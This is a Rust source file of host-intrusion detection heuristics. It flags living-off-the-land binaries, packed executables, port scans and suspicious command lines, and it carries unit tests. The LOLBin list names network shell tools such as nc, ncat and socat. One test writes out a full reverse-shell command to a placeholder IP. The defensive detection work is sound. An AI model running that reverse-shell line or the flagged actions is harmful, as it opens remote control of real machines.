#![forbid(unsafe_code)]
#![allow(dead_code)]
// Detection heuristics: fileless/memory-only, LOLBin, stealth scans, packed bins.
use crate::entropy::shannon;

pub const STEALTH_PORTS: &[u16] = &[23, 445, 3389, 1433, 5900];

#[derive(Debug, Clone, PartialEq)]
pub enum Severity { Low, Medium, High, Critical }

#[derive(Debug, Clone)]
pub struct Finding {
    pub kind: &'static str,
    pub severity: Severity,
    pub detail: String,
}

pub fn is_lolbin(name: &str) -> bool {
    const LOL: &[&str] = &[
        "powershell", "cmd.exe", "wscript", "cscript", "mshta", "rundll32",
        "regsvr32", "certutil", "bitsadmin", "curl", "wget", "nc", "ncat",
        "socat", "python", "perl", "ruby", "php", "node",
    ];
    let low = name.to_lowercase();
    LOL.iter().any(|l| low.contains(l))
}

pub fn packed_binary(data: &[u8]) -> bool {
    // high entropy in first chunk suggests packing/encryption
    if data.len() < 64 { return false; }
    let chunk = &data[..data.len().min(4096)];
    shannon(chunk) > 7.5
}

pub fn stealth_scan_heuristic(dst_ports: &[u16], unique_hosts: usize) -> bool {
    // many distinct privileged ports touched across hosts => scan
    let hits = dst_ports.iter().filter(|p| STEALTH_PORTS.contains(p)).count();
    hits >= 3 || (unique_hosts > 20 && dst_ports.len() > 40)
}

pub fn suspicious_cmdline(cmd: &str) -> Option<Finding> {
    let low = cmd.to_lowercase();
    if low.contains("mmap") && low.contains("prot_exec") {
        return Some(Finding { kind: "fileless-exec", severity: Severity::High,
            detail: "process requested executable mapping".into() });
    }
    if low.contains("ptrace") || low.contains("process_vm_writev") {
        return Some(Finding { kind: "injection", severity: Severity::Critical,
            detail: "ptrace/writev into another process".into() });
    }
    if low.contains("/dev/tcp") || low.contains("bash -i") {
        return Some(Finding { kind: "reverse-shell", severity: Severity::Critical,
            detail: "reverse shell pattern".into() });
    }
    if low.contains("base64") && (low.contains("eval") || low.contains("exec")) {
        return Some(Finding { kind: "obfuscated-exec", severity: Severity::High,
            detail: "base64 decode piped to exec".into() });
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn lolbin() { assert!(is_lolbin("curl")); assert!(!is_lolbin("ls")); }
    #[test]
    fn packed() {
        let data: Vec<u8> = (0..=255).cycle().take(4096).collect();
        assert!(packed_binary(&data));
        assert!(!packed_binary(&[0u8; 100]));
    }
    #[test]
    fn stealth() {
        assert!(stealth_scan_heuristic(&[23,445,3389,1433], 1));
        assert!(!stealth_scan_heuristic(&[80,443], 1));
    }
    #[test]
    fn suspicious() {
        assert!(suspicious_cmdline("x mmap PROT_EXEC y").is_some());
        assert!(suspicious_cmdline("ls -la").is_none());
        assert!(suspicious_cmdline("bash -i >& /dev/tcp/1.2.3.4/4444").is_some());
    }
}
